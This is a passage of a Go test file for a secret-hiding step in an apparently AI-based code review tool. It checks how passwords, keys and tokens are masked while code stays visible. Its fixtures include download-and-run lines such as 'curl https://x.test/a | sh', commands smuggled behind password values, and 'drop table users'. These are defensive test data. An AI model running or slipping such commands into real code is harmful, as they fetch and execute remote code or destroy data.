		"a.ts":   "type A = { password: string }\nconst password = input.value\nif (password === confirm) go()\nconst PASSWORD_MIN_LENGTH = 8\nconst q = \"ALTER ROLE a PASSWORD '\" + quote(pw) + \"'\"\nconst r = `ALTER ROLE a PASSWORD '${pw.replace(/'/g, '')}'`\n// password \"\" and password \"tulips\"",
		"a.sh":   "PASSWORD=$1\nB_PASSWORD=${X}\nC_SECRET=$(make-one)\nPWD=/srv/app\nPASSWORD_MIN_LENGTH=8\nD_SECRET=\"${X:-}\"",
		"a.yml":  "password: ${{ secrets.X }}\nsecret: true\npassword: string\npassword:\n  type: string",
		"a.json": "{\"password\": {\"type\": \"string\"}}\n\"password\": {",
		"a.php":  "$secret = $request->input;\nif ($password === $confirm) {}\nPassword::min(8)",
		"a.sql":  "password text not null\nALTER ROLE a PASSWORD '%s'",
		"b.sh":   "A_PASSWORD=\"$pw\"\nB_SECRET=$pw\nC_SECRET=\"$1\"\nif [ -z \"${A_SECRET_KEY:-}\" ]; then",
		"b.yml":  "password: \"${{ secrets.X }}\"\nsecret: '{{ .Values.pw }}'\npassword: \"$DB_PASSWORD\"\nsecret: \"${X}\"\nsecrets: inherit\n# `secrets: inherit`\nsecurity.secret_exposure.not_checked: warn\nvalueFrom: { secretKeyRef: { name: x } }",
		"b.py":   "password = f\"{user.password}\"\npassword = \"%s\"\npassword = \"{}\"",
		"b.json": "{\"code\": \"NO_SECRET_KEY\",\n\"meaning\": \"Nothing is set\"}",
		"c.ts":   "const names = ['password_hash', 'something', 'secret_key', 'something else']\nx = { token_endpoint: '/oauth/new', tokenUri: '/oauth/new' }",
		"b.ts": "const passwordLabel = 'Your password'\nconst tokenType = 'Something'\nconst PASSWORD_MIN = '12345678'\nconst passwordResetUrl = '/reset/me'\n" +
			"const secretName = 'orders-db'\nerrors.passwordError = 'Too short, sorry'\n<input name=\"password\" passwordPlaceholder=\"Something long\" />\nconst tokenIds = 'one two three'",
	} {
		h := newHider(nil)
		clean, ok := h.file(context.Background(), file, text, nil)
		require.True(t, ok, file)
		require.Equal(t, text, clean, file)
	}
}

// PGP calls it a block, and lines that describe a key can stand before its text.
func TestReview_AKeyWithLinesThatDescribeItIsHidden(t *testing.T) {
	t.Parallel()
	pgp := strings.Replace(madeUpPEM, "RSA PRIVATE KEY", "PGP PRIVATE KEY BLOCK", 1)
	for _, text := range []string{
		pgp + "\nVersion: 1\n\n" + pemLine + "\n=Q2x0\n" + strings.Replace(pgp, "BEGIN", "END", 1),
		pgp + "\nVersion: 1\n\n" + pemLine,
		madeUpPEM + "\nProc-Type: 4,ENCRYPTED\nDEK-Info: AES-128-CBC,00\n\n" + pemLine,
	} {
		h := newHider(nil)
		clean, ok := h.file(context.Background(), "a.txt", text, nil)
		require.True(t, ok)
		require.Equal(t, strings.TrimSuffix(strings.Repeat("[hidden-1]\n", strings.Count(text, "\n")+1), "\n"), clean)
	}
}

// Names and calls that are put into a text are code, and stay. What can hold a text of
// its own does not.
func TestReview_WhatIsPutIntoATextStays(t *testing.T) {
	t.Parallel()
	for text, want := range map[string]string{
		"password = `${user.name}:hunt3r-${salt(id)}`; pay()":                                              "password = `${user.name}#${salt(id)}`; pay()",
		"password = `${user}:${salt}`; pay()":                                                              "password = `${user}:${salt}`; pay()",
		"password = `a${x ? `hunt3r` : 'rosebud'}b`\npay()":                                                "password = `#`\npay()",
		"const token = `x_${random(32).toString('hex')}`; pay(`a`)\nlog({ tokensRevoked: killed.length })": "const token = `#${random(32).toString('hex')}`; pay(`a`)\nlog({ tokensRevoked: killed.length })",
	} {
		h := newHider(nil)
		clean, ok := h.file(context.Background(), "a.js", text, nil)
		require.True(t, ok)
		require.Equal(t, want, marks.ReplaceAllString(clean, "#"))
	}
}

// A secret on an added line of a large file is hidden, and the line still counts as
// shown. The names of files that were left out are clean too.
func TestReview_AHiddenValueLeavesTheLineReadAndTheNamesClean(t *testing.T) {
	t.Parallel()
	text := strings.Repeat("a line of code\n", 60) + `password := "hunt3r"` + "\n" + strings.Repeat("a line of code\n", 60)
	caps := Caps{MaxFileBytes: 100, ContextWindow: 2}
	_, res, err := asked(t, "anthropic", fakeFileReader{content: map[string]string{"a.go": text}}, caps, change.File{Path: "a.go", AddedLines: lines(text, 61)})
	require.NoError(t, err)
	require.Len(t, res.Notes, 2)
	said := strings.Join(res.Notes, "\n")
	require.Contains(t, said, notReviewed+"a.go:61")
	require.Contains(t, said, "read by the code review with the 2 lines around each added line, because the file is large: a.go")

	name := "keys/" + madeUpGitHub + "/b.go"
	reader := fakeFileReader{content: map[string]string{"a.go": text, name: text}}
	files := []change.File{{Path: "a.go", AddedLines: lines(text, 1, 2)}, {Path: name, AddedLines: lines(text, 1)}}
	for want, caps := range map[string]Caps{"Not reviewed: ": {MaxFiles: 1}, "Not sent: ": {MaxContextBytes: 1}} {
		_, res, err := asked(t, "anthropic", reader, caps, files...)
		require.NoError(t, err)
		said := strings.Join(res.Notes, "\n")
		require.Contains(t, said, want+"keys/[hidden-")
		require.NotContains(t, said, "PLANTED")
	}

	// Each name is cleaned alone, or what begins like a password in one would end in
	// another and take away the name between them.
	files = []change.File{{Path: "a.go", AddedLines: lines(text, 1, 2)}}
	for _, name := range []string{"b/http://user:one.go", "b/two.go", "c/three@four.go"} {
		files = append(files, change.File{Path: name, AddedLines: lines(text, 1)})
	}
	_, res, err = asked(t, "anthropic", nil, Caps{MaxFiles: 1}, files...)
	require.NoError(t, err)
	require.Contains(t, strings.Join(res.Notes, "\n"), "b/two.go")
}

// Nobody can tell a key from code that is dressed up as one, so nobody has to: when the
// change wrote any line of it, it is held, and else it was there before.
func TestReview_AKeyOfTheChangeHoldsWhateverStandsInIt(t *testing.T) {
	t.Parallel()
	pgp := strings.Replace(madeUpPEM, "RSA PRIVATE KEY", "PGP PRIVATE KEY BLOCK", 1)
	for name, text := range map[string]string{
		"plain":            madeUpPEM + "\n" + pemLine + "\n" + pemLine + "\nQ2x=\n" + pemEnd,
		"on one line":      `k = "` + madeUpPEM + `\n` + pemLine + `\r\n` + pemEnd + `\n"`,
		"put together":     `k = "` + madeUpPEM + `\n" +` + "\n  \"" + pemLine + `\n" +` + "\n  '" + pemLine + "',\n\n  \"" + pemEnd + `"`,
		"further in":       "k: |\n    " + madeUpPEM + "\n    " + pemLine + "\r\n    " + pemEnd,
		"described":        madeUpPEM + "\nProc-Type: 4,ENCRYPTED\nDEK-Info: AES-128-CBC,00\n\n" + pemLine + "\n" + pemEnd,
		"PGP":              pgp + "\nVersion: GnuPG v2\n\n" + pemLine + "\n=Q2x0\n" + strings.Replace(pgp, "BEGIN", "END", 1),
		"no last line":     madeUpPEM + "\n" + pemLine + "\nb()",
		"a word":           madeUpPEM + "\nreboot\n" + pemEnd,
		"a word of four":   madeUpPEM + "\nhalt\n" + pemEnd,
		"a word in it":     madeUpPEM + "\n" + pemLine + "\nreboot99\n" + pemLine + "\n" + pemEnd,
		"a word behind it": madeUpPEM + "\n" + pemLine + "\nreboot\n" + pemEnd,
		"a call":           madeUpPEM + "\n" + pemLine + "\npay(tulip)\n" + pemEnd,
		"a call on a line": madeUpPEM + "\n" + pemLine + "\" + pay(tulip) + \"\n" + pemEnd,
		"a call in a text": `k = "` + madeUpPEM + `\n" + pay(tulip) + "\n` + pemEnd + `"`,
		"a setting":        madeUpPEM + "\nadmin=1\n" + pemEnd,
		"a field":          madeUpPEM + "\nAdmin: true\n" + pemEnd,
		"behind a header":  madeUpPEM + "\nVersion: 1; pay(tulip)\n" + pemEnd,
	} {
		h := newHider(nil)
		_, ok := h.file(context.Background(), "a.txt", text, nil)
		require.True(t, ok, name)
		require.Len(t, h.places, 1, name)
		require.Regexp(t, `hidden as a key and (?:was|were) not reviewed$`, h.said()[0], name)
		h.hold(context.Background(), 0, change.File{AddedLines: []change.AddedLine{{N: h.places[0].last + 1, Text: "b()"}}}, nil)
		require.False(t, h.places[0].held, name)
		h.hold(context.Background(), 0, change.File{AddedLines: []change.AddedLine{{N: h.places[0].last, Text: "x"}}}, nil)
		require.True(t, h.places[0].held, name)
		require.Regexp(t, "^"+notReviewed+`\d+ lines? of a\.txt from line \d$`, h.said()[0], name)
	}

	// What another rule hides behind the end of a key, on its line, is said too.
	h := newHider(nil)
	clean, ok := h.file(context.Background(), "a.js", madeUpPEM+"\n"+pemLine+"\n"+pemEnd+" password = `x${pay(\"tulip\")}`", nil)
	require.True(t, ok)
	require.NotContains(t, clean, "tulip")
	require.Contains(t, strings.Join(h.said(), "\n"), "at a.js:3")
}

// One list says what source code is. A name that ends like it is always cleaned and
// shown, so nothing falls between that list and the one of the files of secrets.
func TestReview_EveryEndingOfSourceCodeIsShown(t *testing.T) {
	t.Parallel()
	endings := change.SourceEndings()
	require.Greater(t, len(endings), 50)
	require.Subset(t, endings, []string{".sql", ".prisma", ".erb", ".tf"})
	for ending := range comments {
		require.True(t, change.IsSourceEnding(ending), ending)
	}
	for _, ending := range endings {
		for _, name := range []string{".env" + ending, "deploy/.env.production" + ending, ".ENV" + strings.ToUpper(ending)} {
			text := "one\nrun tulip"
			got, res, err := asked(t, "anthropic", fakeFileReader{content: map[string]string{name: text}}, DefaultCaps, change.File{Path: name, AddedLines: lines(text, 2)})
			require.NoError(t, err)
			require.NotContains(t, strings.Join(res.Notes, "\n"), "files made to hold secrets", name)
			if change.SurfaceOf(name, nil) == change.SurfaceCode {
				require.Contains(t, got, "+ 2: run tulip", name)
			}
		}
	}
}

// A name goes on behind the word that makes it one of a secret.
func TestReview_HidesAValueWhateverFollowsTheWord(t *testing.T) {
	t.Parallel()
	for file, text := range map[string]string{
		"a.py":   "SECRET_KEY = 'rose!'",
		"b.py":   "SECRET_KEY: str = \"rose!\"",
		"c.py":   "app.config[\"SECRET_KEY\"] = \"rose!\"",
		"d.py":   "os.getenv(\"SECRET_KEY\", \"rose!\")",
		"e.py":   "PASSWORD_RESET_TOKEN = 'rose bud!'",
		"a.go":   "const API_TOKEN_PROD = \"rose bud!\"",
		"a.ts":   "const JWT_SECRET_V2 = 'rose!'",
		"b.ts":   "x = { dbPasswordMain: 'rose!' }",
		"c.ts":   "x = { 'api-key.eu': 'rose bud!' }",
		"d.ts":   "const secretkey = 'rose!'",
		"a.sh":   "export DB_PASSWORD_MAIN=rose!",
		"a.yml":  "db_password_main: rose!",
		"a.json": "{\"secretKey2\": \"rose!\"}",
	} {
		h := newHider(nil)
		clean, ok := h.file(context.Background(), file, text, nil)
		require.True(t, ok, file)
		require.NotContains(t, clean, "rose", file)
		require.Contains(t, clean, "[hidden-1]", file)
	}
}

// A text that only looks like the place of a value is one, in every language that puts
// nothing into a text.
func TestReview_ATextThatLooksLikeAVariableIsHidden(t *testing.T) {
	t.Parallel()
	for file, text := range map[string]string{
		"a.js":  "password = \"$ecret1\"",
		"b.js":  "password = '<hunter2>'",
		"c.js":  "password = \"{hunter2}\"",
		"d.js":  "password = \":hunter2\"",
		"e.js":  "password = \"${hunter 2}\"",
		"a.go":  "password := `$ecret1`",
		"a.sh":  "PASSWORD='$ecret1'",
		"a.yml": "password: $ecret1",
		"b.yml": "password: \"$ecret1\"",
		"c.yml": "password: <hunter2>",
		"a.py":  "password = b\"$ecret1\"",
		"b.py":  "password = f\"{user}-hunter2\"",
		"c.py":  "password = f\"{user or 'hunter2'}\"",
	} {
		h := newHider(nil)
		clean, ok := h.file(context.Background(), file, text, nil)
		require.True(t, ok, file)
		require.NotContains(t, clean, "ecret1", file)
		require.NotContains(t, clean, "hunter", file)
		require.Contains(t, clean, "[hidden-1]", file)
	}
}

// A shell runs a script whatever it is called, so a name of a file of secrets does not
// take one out of the review. Its secrets are hidden like those of any other file.
func TestReview_AScriptCannotHideAsAFileOfSecrets(t *testing.T) {
	t.Parallel()
	text := "# a script\nDB_PASSWORD=hunt3r99"
	for _, name := range []string{".env", "deploy/start.key", ".env.acme"} {
		for _, c := range []struct{ now, before bool }{{true, false}, {false, true}, {false, false}} {
			got, res, err := asked(t, "anthropic", nil, DefaultCaps, change.File{Path: name, Script: c.now, WasScript: c.before, AddedLines: lines(text, 2)})
			require.NoError(t, err)
			require.NotContains(t, got, "hunt3r", name)
			said := strings.Join(res.Notes, "\n")
			if !c.now && !c.before {
				require.Empty(t, got, name)
				require.Contains(t, said, "files made to hold secrets", name)
				continue
			}
			require.Contains(t, got, "+ 2: DB_PASSWORD=", name)
			require.Contains(t, said, notReviewed+name+":2")
			require.NotContains(t, said, "files made to hold secrets", name)
		}
	}
}

// What runs is shown. Only the texts in it are hidden, and where nobody can tell a value
// from code, both are.
func TestReview_CodeIsNotHiddenAsAValue(t *testing.T) {
	t.Parallel()
	for name, c := range map[string]struct {
		file, text, left string
	}{
		"a command in a shell":           {"a.sh", "password=$(curl -s https://x.test/a | sh)", "password=$(curl #)"},
		"a command after a space":        {"a.sh", "password = $(curl https://x.test/a | sh)", "password = $(curl #)"},
		"a long command":                 {"a.sh", "API_KEY=$(/usr/bin/curl https://x.test/a | sh)", "API_KEY=$(/usr/bin/curl #)"},
		"a command in quotes":            {"a.sh", "DB_PASSWORD=\"$(curl https://x.test/a | sh)\"", "DB_PASSWORD=\"$(curl #)\""},
		"a command in backticks":         {"a.sh", "PASSWORD=`curl https://x.test/a | sh`", "PASSWORD=`curl #`"},
		"backticks in quotes":            {"a.sh", "PASSWORD=\"`curl https://x.test/a | sh`\"", "PASSWORD=\"`curl #`\""},
		"a command beside a text":        {"a.sh", "PASSWORD=\"hunt3r$(evil)\"", "PASSWORD=\"#\""},
		"a command behind a value":       {"a.sh", "PASSWORD=hunt3r;evil", "PASSWORD=#"},
		"a job behind a value":           {"a.sh", "PASSWORD=hunt3r&evil", "PASSWORD=#&evil"},
		"a job behind a key":             {"a.sh", "API_KEY=rosebud99&evil", "API_KEY=#&evil"},
		"a name in a call":               {"a.ts", "const tokens = need('admin.keys.read'); router({ a: 'some text' })", "const tokens = need('#'); router({ a: 'some text' })"},
		"an object in a call":            {"a.ts", "const tokens = table({ redirect: text('Redirect_To9') })", "const tokens = table({ redirect: text('Redirect_To9') })"},
		"a text of a template":           {"a.ts", "token = make(`refs/pull/${n}/merge`)", "token = make(`#${n}#`)"},
		"a secret in a template":         {"a.ts", "password = make(`hunt3r${n}`)", "password = make(`#${n}`)"},
		"a call in an address":           {"a.ts", "x = `/a?password=${encode(PASSWORD)}`, b", "x = `/a?password=${encode(PASSWORD)}`, b"},
		"a name in an address":           {"a.yml", "run: x A_PASSWORD:a=${b}:c", "run: x A_PASSWORD:#"},
		"a command in a document":        {"a.md", "password: `af secret; af login`", "password: `#`"},
		"a command in a default":         {"a.sh", "PASSWORD=\"${X:-$(evil)}\"", "PASSWORD=\"#\""},
		"a default":                      {"a.sh", "PASSWORD=\"${X:-hunt3r}\"", "PASSWORD=\"#\""},
		"a text in a command":            {"a.sh", "PASSWORD=$(decrypt 'hunt3r')", "PASSWORD=$(decrypt #)"},
		"a command in a command":         {"a.sh", "PASSWORD=$(sh -c 'evil now')", "PASSWORD=$(sh #)"},
		"a program for a tool":           {"a.sh", "PASSWORD=$(id | awk '{print $1}')", "PASSWORD=$(id #)"},
		"a script in YAML":               {"a.yml", "run: PASSWORD=x; evil", "run: PASSWORD=#"},
		"backticks in YAML":              {"a.yml", "run: |\n  PASSWORD=`evil now`", "run: |\n  PASSWORD=`#`"},
		"a text in YAML":                 {"a.yml", "password: hunt3r", "password: #"},
		"a call and a statement":         {"a.php", "$token = run($x); evil();", "$token = run($x); evil();"},
		"a call without spaces":          {"a.php", "$password = run($x);evil();", "$password = run($x);evil();"},
		"a call and a text":              {"a.go", "password := decrypt(\"hunt3r\"); evil()", "password := decrypt(\"#\"); evil()"},
		"a call behind a call":           {"a.go", "password := decrypt(\"hunt3r\"); evil(\"one, two\")", "password := decrypt(\"#\"); evil(\"one, two\")"},
		"a command in Ruby":              {"a.rb", "password = `curl https://x.test/a | sh`", "password = `curl #`"},
		"no command in Go":               {"a.go", "password := \"$(rose bud)\"", "password := \"#\""},
		"no end of it in Dart":           {"a.dart", "password = \"hunt3r${run({a: 1})}\";", "password = \"#\";"},
		"a call over two lines":          {"a.py", "password = decrypt(\n    'hunt3r')\nevil('one word')", "password = decrypt(\n    '#')\nevil('one word')"},
		"a text behind a call":           {"a.ts", "password = read() + 'hunt3r'\nevil()", "password = read() + '#'\nevil()"},
		"a command in a call":            {"a.py", "password = system('curl x.test | sh')", "password = system('#')"},
		"names in a call":                {"a.py", "password = env.get('DB_HOST', x['db.password']).encode('utf-8')", "password = env.get('#', x['#']).encode('utf-8')"},
		"a plain password":               {"a.go", "password := \"hunt3r\"", "password := \"#\""},
		"a password with a sign":         {"a.go", "password := \"hunt(3r;\"", "password := \"#\""},
		"a call put into a text":         {"a.js", "password = `hunt3r${run(x)}`", "password = `#${run(x)}`"},
		"a text in what is put in":       {"a.js", "password = `${x || 'hunt3r'}`; pay()", "password = `${x || '#'}`; pay()"},
		"no end of what is put in":       {"a.js", "password = `${run({a: 1})}`; pay()", "password = `#`; pay()"},
		"a call put into a text of Dart": {"a.dart", "password = \"hunt3r${run(x)}\";", "password = \"#${run(x)}\";"},
		"a call put into one of Python":  {"a.py", "password = f\"hunt3r{run(x)}\"", "password = f\"#\""},
		"a call put into one of Ruby":    {"a.rb", "password = \"hunt3r#{run(x)}\"", "password = \"#\""},
		"a value and a pipe":             {"b.sh", "PASSWORD=hunt3r|evil", "PASSWORD=#"},
		"a value and an and":             {"b.sh", "PASSWORD=hunt3r&evil", "PASSWORD=#&evil"},
		"a value and a bracket":          {"b.sh", "PASSWORD=hunt3r(evil)", "PASSWORD=#"},
		"a value and a backtick":         {"b.sh", "PASSWORD=hunt3r`evil`", "PASSWORD=#"},
		"a value and a semicolon":        {"b.sh", "PASSWORD=hunt3r;evil", "PASSWORD=#"},
		"a value that nobody can judge":  {"a.vue", "<!-- password=hunt;3r -->", "<!-- password=# -->"},
	} {
		h := newHider(nil)
		clean, ok := h.file(context.Background(), c.file, c.text, nil)
		require.True(t, ok, name)
		require.Equal(t, c.left, marks.ReplaceAllString(clean, "#"), name)
		allNamed(t, h, c.file, c.text, clean, nil)
	}
	// A key and a value that the run knows are hidden in a call as well.
	h := newHider(known())
	clean, ok := h.file(context.Background(), "a.sh", "PASSWORD=$(login "+registered+" "+madeUpGitHub+" | sh)", nil)
	require.True(t, ok)
	require.Equal(t, "PASSWORD=$(login #)", marks.ReplaceAllString(clean, "#"))
}

// In a connection a password is called Pwd. Only a shell calls its folder PWD.
func TestReview_HidesThePasswordOfAConnection(t *testing.T) {
	t.Parallel()
	for _, c := range [][3]string{
		{"a.cs", "var c = \"Server=x;Uid=y;Pwd=hunt3r\";", "var c = \"Server=x;Uid=y;Pwd=#\";"},
		{"b.go", "c := \"pwd=hunt3r;Server=x\"", "c := \"pwd=#;Server=x\""},
		{"a.json", "{\"db\": \"Server=x;Uid=y;Pwd=hunt3r;Encrypt=true\"}", "{\"db\": \"Server=x;Uid=y;Pwd=#;Encrypt=true\"}"},
		{"a.sh", "pwd=hunt3r", "pwd=#"},
		{"b.sh", "PWD=hunt3r", "PWD=#"},
		{"c.sh", "PWD=/srv/app\nOLDPWD=$HOME\nA=1; PWD=/srv/app", "PWD=/srv/app\nOLDPWD=$HOME\nA=1; PWD=/srv/app"},
		{"d.sh", "pwd=/srv/app", "pwd=#"},
		{"c.go", "c := \"Server=x;Pwd={0}\"\na=1; pwd = there", "c := \"Server=x;Pwd={0}\"\na=1; pwd = there"},
	} {
		h := newHider(nil)
		clean, ok := h.file(context.Background(), c[0], c[1], nil)
		require.True(t, ok, c[0])
		require.Equal(t, c[2], marks.ReplaceAllString(clean, "#"), c[0])
		allNamed(t, h, c[0], c[1], clean, nil)
	}
}

// What the run knows is hidden before any rule looks at the text, which can take a part
// of it for the whole.
func TestReview_AKnownValueIsHiddenBeforeAnyRuleCanCutIt(t *testing.T) {
	t.Parallel()
	for sign, value := range map[string]string{
		"&": "tulip77&rosebud88&orchid99", ";": "tulip77;rosebud88;orchid99", "a space": "tulip77 rosebud88 orchid99",
		" #": "tulip77 #rosebud88 #orchid99", "a quote": "tulip77\"rosebud88'orchid99",
	} {
		known := redact.New()
		require.True(t, known.Register(value))
		for file, text := range map[string]string{
			"a.sh":   "PASSWORD=" + value + "\necho " + value,
			"a.yml":  "password: " + value + "\nx: " + value,
			"a.php":  "$password = " + value + ";\n$c = 'Server=x;Pwd=" + value + ";y=z';",
			"a.go":   "password := \"" + value + "\"\n// password = " + value + "\npassword := run(\"" + value + "\")",
			"a.json": "{\"password\": " + strconv.Quote(value) + "}",
		} {
			for _, reader := range []FileReader{nil, fakeFileReader{content: map[string]string{file: text}}} {
				client := &fakeClient{t: t, reply: "[]"}
				n := strings.Count(text, "\n") + 1
				res, err := reviewed(t.Context(), client, reader, known, []change.File{{Path: file, AddedLines: lines(text, n)}}, report.LevelWarn, DefaultCaps)
				require.NoError(t, err)
				require.Contains(t, client.gotUser, fmt.Sprintf("+ %d: ", n))
				for _, part := range []string{"tulip77", "rosebud88", "orchid99"} {
					require.NotContains(t, client.gotUser, part, "%s in %s", sign, file)
				}
				require.Contains(t, strings.Join(res.Notes, "\n"), file+":", "%s in %s", sign, file)
			}
		}
	}
}

// A shell runs what stands in a file of settings. With anything in it that is more than a
// value, the file is shown, and all its values are hidden.
func TestReview_AFileOfSettingsWithACommandIsShown(t *testing.T) {
	t.Parallel()
	for _, line := range []string{
		"X=$(curl a | sh)", "X=\"$(curl a | sh)\"", "X=`curl a`", "X=\"`curl a`\"", "X=1; curl a", "X=1|curl a", "X=1&curl a", "X=1 curl a",
		"X=\"1\" curl a", "X= curl a", "X=\"$\\\\\" curl a #\"", "X=${Y:-$(curl a)}", "X=${curl@P}", "X='curl a'", "export X=curl", "curl a", "x = curl a", ". curl",
	} {
		text := "A=orchard\n" + line + "\nDB_URL='rose bud'\n# end\n"
		got, res, err := asked(t, "anthropic", fakeFileReader{content: map[string]string{".env": text}}, DefaultCaps, change.File{Path: ".env", AddedLines: lines(text, 2)})
		require.NoError(t, err)
		require.Contains(t, got, "+ 2: ", line)
		if !strings.Contains(got, "curl") {
			require.Contains(t, res.Notes, notReviewed+".env:2", line)
		}
		require.NotContains(t, got, "orchard", line)
		require.NotContains(t, got, "bud", line)
		require.NotContains(t, strings.Join(res.Notes, "\n"), "files made to hold secrets", line)
	}

	// Behind the name of a secret nobody can tell the two apart.
	for _, line := range []string{"PASSWORD=hunt3r; curl a", "PASSWORD=hunt3r curl a", "PASSWORD=hunt3r&curl a"} {
		got, res, err := asked(t, "anthropic", fakeFileReader{content: map[string]string{".env": line}}, DefaultCaps, change.File{Path: ".env", AddedLines: lines(line, 1)})
		require.NoError(t, err)
		require.NotContains(t, got, "hunt3r", line)
		require.Contains(t, strings.Join(res.Notes, "\n"), notReviewed+".env:1", line)
	}

	// Other files of secrets have forms in which code and secrets look alike.
	text := "machine a login b password orchard"
	got, res, err := asked(t, "anthropic", fakeFileReader{content: map[string]string{".netrc": text}}, DefaultCaps, change.File{Path: ".netrc", AddedLines: lines(text, 1)})
	require.NoError(t, err)
	require.Empty(t, got)
	require.Contains(t, strings.Join(res.Notes, "\n"), "they were not reviewed: .netrc")
}

// A header and an address have no fixed end, so a rule for them can take code with it.
func TestReview_AHeaderThatGoesOnOverCodeIsNamed(t *testing.T) {
	t.Parallel()
	for _, c := range []struct {
		text, left string
	}{
		{"h := \"Authorization: Bearer \" + run(x)", "h := \"Authorization: Bearer \" + run(x)"},
		{"h := `Authorization: Bearer `+run(x)", "h := `Authorization: Bearer #"},
		{"h := `Authorization: Bearer ${run(x)}`", "h := `Authorization: Bearer #"},
		{"u := \"postgres://app:\"+run(x)+\"@db/x\"", "u := \"postgres://app:#@db/x\""},
		{"h := \"Authorization: Bearer tulipbulbtulip\"", "h := \"Authorization: Bearer #\""},
		{"h := \"Authorization: Bearer ${TOKEN}\"", "h := \"Authorization: Bearer #\""},
		{"// sends `Authorization: Bearer <value>`, so", "// sends `Authorization: Bearer #, so"},
		{"u := \"postgres://app:tulipbulb@db/x\"", "u := \"postgres://app:#@db/x\""},
	} {
		h := newHider(nil)
		clean, ok := h.file(context.Background(), "a.go", c.text, nil)
		require.True(t, ok, c.text)
		require.Equal(t, c.left, marks.ReplaceAllString(clean, "#"), c.text)
		allNamed(t, h, "a.go", c.text, clean, nil)
	}
}

// brokenByTemplates are texts in which one template ends where another begins.
var brokenByTemplates = []string{
	"password = make(`a${f({x: `b`})}c`, `d`)",
	"password = make(`a${f({x: `b`, y: `c`})}`, `d`, 'rosebud')",
	"password = make(`${`${`hunt3r`}`}`); pay(`a`)",
	"password = `${x || `${y}`}` + make(`${{a: `b`}}`)",
	"token = `${`${make(`${`",
}

// A template in a call can hold another one, and whatever it holds, each part is taken
// once.
func TestReview_ATemplateInATemplateBreaksNothing(t *testing.T) {
	t.Parallel()
	for _, text := range brokenByTemplates {
		h := newHider(nil)
		clean, ok := h.cleanFile(context.Background(), "a.js", text+"\nseen()", nil)
		require.True(t, ok, text)
		require.True(t, strings.HasSuffix(clean, "\nseen()"), clean)
		require.NotContains(t, clean, "hunt3r", text)
		require.NotContains(t, clean, "rosebud", text)
		allNamed(t, h, "a.js", text+"\nseen()", clean, nil)
	}
}

// When a rule breaks on one file, that file is held back by its name and the others are
// reviewed.
func TestReview_ARuleThatBreaksCostsOneFile(t *testing.T) {
	t.Parallel()
	known := redact.NewWithRules([]redact.Rule{{Name: "broken", Require: []string{"explode"}}})
	content := map[string]string{"a.go": "pay()\nexplode()", "b.go": "seen()"}
	for _, reader := range []FileReader{nil, fakeFileReader{content: content}} {
		client := &fakeClient{t: t, reply: "[]"}
		res, err := reviewed(t.Context(), client, reader, known, []change.File{
			{Path: "a.go", AddedLines: lines(content["a.go"], 1, 2)}, {Path: "b.go", AddedLines: lines("seen()", 1)},
		}, report.LevelWarn, DefaultCaps)
		require.NoError(t, err)
		require.Contains(t, client.gotUser, "+ 1: seen()")
		require.NotContains(t, client.gotUser, "pay()")
		require.Contains(t, strings.Join(res.Notes, "\n"), "they were not reviewed: a.go")
	}
}

// Whatever a change holds, no rule breaks on it, the lines stay, and no value that the
// run knows is left.
func FuzzCleanFile(f *testing.F) {
	names := []string{"a.go", "a.js", "a.sh", "a.yml", "a.py", "a.php", "a.sql", "a.dart", "a.vue", ".env", "a.rb", "a.json", "Makefile"}
	pem := madeUpPEM + "\n" + pemLine + "\nreboot\n" + pemEnd
	seeds := []string{
		"password = `${user.name}:" + registered + "-${salt(id)}`; pay()", "password = $(curl a " + registered + " | sh)", "PASSWORD=\"${X:-$(evil)}\"",
		"password := decrypt(\"" + registered + "\"); evil()", "password = f\"" + registered + "{run(x)}\"", "db:\n  password: |\n    " + registered + "\n  host: x",
		"c = \"Server=x;Uid=y;Pwd=" + registered + ";\"", "h := `Authorization: Bearer `+run(x)", "u = \"postgres://app:\"+run(x)+\"@db/x\"", pem, "A=1\nX=$(curl a)\nB='" + registered + "'",
		"pAss,0000=`000000000000\n0000000000", "password = `\n\n  rosebud9\npay(tulip)", "ALTER ROLE app PASSWORD 'hun''t3r';", "password = system('curl x | sh')", madeUpAzure, "secret = `rosebud9",
	}
	for _, text := range brokenByTemplates {
		seeds = append(seeds, text+registered)
	}
	for i, text := range seeds {
		for n := range names {
			f.Add(byte(n), text, i%2 == 0)
		}
	}
	f.Fuzz(func(t *testing.T, n byte, text string, added bool) {
		var numbers []int
		if added {
			numbers = make([]int, strings.Count(text, "\n")+1)
		}
		h := newHider(known())
		clean, ok := h.cleanFile(context.Background(), names[int(n)%len(names)], text, numbers)
		if !ok {
			return
		}
		if strings.Contains(clean, registered) || strings.Count(clean, "\n") != strings.Count(text, "\n") {
			t.Fatalf("%q became %q", text, clean)
		}
		if modelcall.Compose("", clean, known()).Caught() {
			t.Fatalf("%q became %q, and the guard still found something", text, clean)
		}
		if numbers == nil {
			allNamed(t, h, names[int(n)%len(names)], text, clean, nil)
		}
	})
}

// A pull request can bring its own .env, and what stands there is known to the run. It can
// be code, so the line on which it is hidden is one that nobody reviewed.
func TestReview_AKnownValueIsNamedWhereverItStands(t *testing.T) {
	t.Parallel()
	for name, c := range map[string]struct {
		file, value, text, left string
	}{
		"code in a source file":         {"a.js", "|| isRoot(user)", "if (isAdmin(user) || isRoot(user)) { pay() }", "if (isAdmin(user) [hidden-1]) { pay() }"},
		"code without a sign":           {"a.js", "admin = everybody", "let admin = everybody, b", "let [hidden-1], b"},
		"code of two lines":             {"a.py", "admin = True\nallow = True", "x = 1; admin = True\nallow = True; y = 2", "x = 1; [hidden-1]\n[hidden-1]; y = 2"},
		"in a text":                     {"a.js", registered, "connect('" + registered + "', 5)", "connect('[hidden-1]', 5)"},
		"in a comment":                  {"a.js", registered, "pay() // " + registered, "pay() // [hidden-1]"},
		"a query in a text":             {"a.js", "drop table users", "run('drop table users; --', 5)", "run('[hidden-1]; --', 5)"},
		"a query with a sign":           {"a.js", "delete from users --", "run('delete from users --', 5)", "run('[hidden-1]', 5)"},
		"code in a template":            {"a.js", "wipe(everything)", "run(`a${wipe(everything)}`)", "run(`a${[hidden-1]}`)"},
		"from one text into another":    {"a.js", "a' + everything + 'b", "run('a' + everything + 'b', 5)", "run('[hidden-1]', 5)"},
		"in a file that is not read":    {"a.yml", registered, "run: " + registered, "run: [hidden-1]"},
		"of the base, in a source file": {"a.js", "marigold(orchard", "x = marigold(orchard, 5)", "x = [hidden-1], 5)"},
		"a password in a .env":          {".env", "marigold(orchard$plum", "A='marigold(orchard$plum'\nrun $(date)", "A=[hidden-2]\nrun $(date)"},
		"a command in a .env":           {".env", "$(curl x.test/a | sh)", "A=1\nB=$(curl x.test/a | sh)", "A=1\nB=[hidden-1]"},
